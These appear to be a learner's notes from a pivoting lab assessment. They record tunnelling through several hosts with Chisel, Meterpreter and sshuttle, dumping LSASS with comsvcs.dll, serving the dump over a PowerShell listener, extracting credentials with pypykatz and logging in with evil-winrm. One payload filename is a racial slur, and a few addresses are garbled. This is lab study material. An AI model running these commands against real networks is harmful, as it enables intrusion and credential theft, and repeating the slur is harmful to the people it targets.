___
Type: Skill Assessment
Tags: #assessment #htb #pivoting 
Links: [[Introduction to Pivoting, Tunneling and Port Forwarding]], [[Meterpreter Tunnelling and port forwarding]], [[Port Forwarding with Netsh]], [[SOCKS5 Tunneling with Chisel]], [[Pivoting]], [[Common services Assessment]], [[6. Lateral Movement]], [[Attacking LSASS]], 
___
A team member started an assessment and left it in the middle, the team member left a web shell for us to get back to our assessments. 

### Mission:
* Access the webshell from our warmachine
* Use the webshell to enumerate the hosts of the internal network
* Continue enumerating, and pivot as many times as needed and capture the flag
* Utilize any gathered information, data, credentials or scripts, that can help us enable our lateral moving efforts
* Grab as **many** flags as possible

Tips/notes to self:
Make sure to test various pivoting methods depending on the services and limitations in each target.
Make sure to map the lateral movements and network

Got access to a webshell, at:
```
10.129.123.163
```
Local address `172.16.5.15/16`
Enumerating local home users directories inside `/home/webadmin`:

```
in order to reach server01 or other servers in the subnet from here you have to us the user account:mlefay
with a password of :
Plain Human work!
```
`mlefay:Plain Human work!`
Found a ssh key in the directory also `id_rsa`
With this we can begin enumerating hosts to be able to move laterally:
```
sudo nmap -sS -sV -sC -A 172.16.5.0/16
```
Web shell does not have nmap downloaded making me assume that I need to create a pivot to it and pass my traffic through to the `server01`:
At first because I had a webshell, it made sense to me to attempt to proxy the traffic through http, using a tool like `rpivot`, but encountered many issues so opted for `Chisel` a more modern stable tool.

Even after trying chisel, and proxychaining the nmap scans, it didn't work effectively/took long time. So I opted to set up a meterpreter shell. After creating the payload compatible with a Linux machine `linux/x64/meterpreter/reverse_tcp` I managed to use Metasploit own tcp scan modules that helped me find the target on the internal network. We knew the target had ssh enabled and open so we scanned the ssh ports, creating a route through the meterpreter session, to the internal network: 
```
172.16.5.35
```

possible targets: 
```
ping 172.16.6.354
ping 172.16.6.35
ping 172.16.6.5
ping 172.16.6.25
ping 172.16.5.15
```
Check connections locally Windows PowerShell:
```
netstat -ano
```

```
wget http://172.16.5.35:6996/alhamdullilah
```
Although it was very difficult, to set a "http server" for exfiltrating files in windows:
```
$l=New-Object System.Net.HttpListener;$l.Prefixes.Add('http://+:6699/');$l.Start();while($l.IsListening){$c=$l.GetContext();$f=[System.IO.File]::ReadAllBytes('C:\lsass.zip');$c.Response.OutputStream.Write($f,0,$f.Length);$c.Response.Close()}
```

After exfiltrating the `lsass.dmp` file and opening it using `pypykatz`:
```
pypykatz lsa minidump lsass.dmp
```
```
vfrank:Imply wet Unmasked!
```

Now we can pivot the windows `172.16.5.35` leveraging ssh, using a tool called `sshuttle`, lets try it:
```
proxychains sudo sshuttle -e "ssh -i id_rsa" -r mlefay@172.16.5.35
```

It seems like proxychains and sshuttle routing methods conflict with each other, meaning they will not work reliably together, I must proxy the ssh traffic using ssh's proxying capabilities:
```
sudo sshuttle -e "ssh -i id_rsa -o ProxyCommand='nc -X 5 -x 127.0.0.1:1080 %h %p'" -r mlefay@172.16.5.35 0.0.0.0/0
```

sshuttle, seems to only be able to work while against a Linux ssh server, meaning because our target is a windows using ssh, we must manually pivot using ssh and proxying.
```
ssh -i id_rsa -N -D 9050 -o ProxyCommand='socat - SOCKS5:127.0.0.1:%h:%p,socksport=1080' mlefay@172.16.5.35
```
because double proxying seems complicated to me I will attempt to set up a meterpreter shell in the second windows target, and when inside leverage `msfconsole's` scanning tools. When creating the payload im not sure which port of the **first pivot**, is forwarded to me so I need to check. In Linux pivot to check for that, 
```
ss -a
```
After checking, I noticed that the connection I set with the pivot, is only one way connection, to the internal network, meaning that to get a regular reverse that is the internal target connects to me, i need to set up another port forward, or a bind shell.
```
msfvenom -p windows/x64/meterpreter/bind_tcp LPORT=6969 -f exe > niggers.exe
```

When setting up the handler in msfconsole, we need to make sure to proxy our traffic using proxychains, setting it to quiet mode:
```
proxychains -q msfconsole
```
After we get the meterpreter session, we can add a route through the meterpreter and further enumerate the network.
```
meterpreter > background
[*] Backgrounding session 1...
msf exploit(multi/handler) > route add 172.16.5.0 255.255.255.0 1
```
Run tcp scanner on it to find more hosts on the network:
```
use auxiliary/scanner/portscan/tcp
```
Because I used proxychains, it messed up the way the portscanner packets were being received, so I had to manually using another chisel connection, connect to the current chisel connection, and then forward my port to the target's port that I started the bind shell on.
```
./chisel_static client 10.10.14.60:1234 7777:172.16.5.35:6969
```
Now on my machine its listening on `172.0.0.1:7777`

When doing a portforward like this, a meterpreter shell that is staged, has to send its stages across and back, during this communication things can go wrong, specially since the portforward I made is unidirectional. Because of this it is much better to use a stageless payload. 

This didn't help me, the communication is iffy and the port forward or the firewall is blocking me, what I'm going to do now for host discovery is import a standalone script into the ssh server to scan for other hosts in the local network.
After some research I found a tool called `fscan` that is specifically tailored to be used during pivots, by running the scans directly on the target's network card.

After downloading fscan on the target:
```
 .\fscan_2.1.3_windows_x64.exe -h 172.16.5.0/16 -p 21,22,53,80,3389 -o result.txt
```
found 
```
172.16.6.35, 172.16.6.25, 172.16.6.45
```
didn't work, i guess we can double pivot using chisel lol.
First pivot:
C2:
```
./chisel_static server -p 9001 --socks5 --reverse 
```
Target ubuntu(First Pivot):
```
./chisel_static client 10.10.14.60:9001 R:1080:socks
```

Second pivot:
Ubuntu pivot:
```
./chisel_static server -p 9002 --socks5 --reverse
```
Windows target(Second Pivot):
```
./chisel.exe client 172.16.5.15:9002 R:9050:socks
```

After succesfully creating the double pivot, now its important to understand what is going on inside the second pivot, and the networks we can access now that we pivoted, lets analyze this command:
```
PS C:\Users\mlefay> arp -a

Interface: 172.16.5.35 --- 0x4
  Internet Address      Physical Address      Type
  172.16.5.15           00-50-56-8a-c6-fe     dynamic
  172.16.255.255        ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static

Interface: 172.16.6.35 --- 0x5
  Internet Address      Physical Address      Type
  172.16.6.45           00-50-56-8a-90-4c     dynamic
  172.16.255.255        ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
```
As we can see there is two network interfaces, one that the ubuntu can access and one that accesses the other side of the network. As we can see `172.16.6.45` seems to be in the other side of the network, probably the DC.

Lets scan it using the standalone script `fscan`:
```
 .\fscan_2.1.3_windows_x64.exe -h 172.16.6.45 -p 1-65535 -t 250 -o scan.txt
```
It revealed that the target:
```
172.16.6.45
```
Has only ssh open.
seems like the DC doesn't accept vfrank.
```
vfrank:Imply wet Unmasked!
```
scanned thoroughly the `172.16.6.25`, has a lot of open ports including `SMB`
YES IT WORKED:
```
Password for [INLANEFREIGHT\vfrank]:

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        Users           Disk      
```

The target has `WINRM` lets try to authenticate to it.
```
proxychains evil-winrm 
```
```
*Evil-WinRM* PS C:\> cat Flag.txt
N3tw0rk-H0pp1ng-f0R-FuN
```
Now lets try to understand what role or how I can leverage this system for reaching the DC.
Similar to the previous pivot (Windows) this one also has two network interfaces one facing the DC:
```
*Evil-WinRM* PS C:\> arp -a

Interface: 172.16.10.25 --- 0x4
  Internet Address      Physical Address      Type
  172.16.10.5           00-50-56-8a-44-6a     dynamic
  172.16.255.255        ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  239.255.255.250       01-00-5e-7f-ff-fa     static

Interface: 172.16.6.25 --- 0x9
  Internet Address      Physical Address      Type
  172.16.6.35           00-50-56-8a-08-ec     dynamic
  172.16.255.255        ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  239.255.255.250       01-00-5e-7f-ff-fa     static

```

Let me try to exfiltrate the `lsass`:**2**
```
tasklist | findstr lsass
```
```
rundll32 C:\windows\system32\comsvcs.dll, MiniDump 672 C:\lsass.dmp full
```
Lets download the `lsass` using SMB shares available.
From second Windows pivot.
Set a static port forward from the second windows pivot: 
```
netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=172.16.10.25 connectport=22 connectaddress=172.16.10.45
```

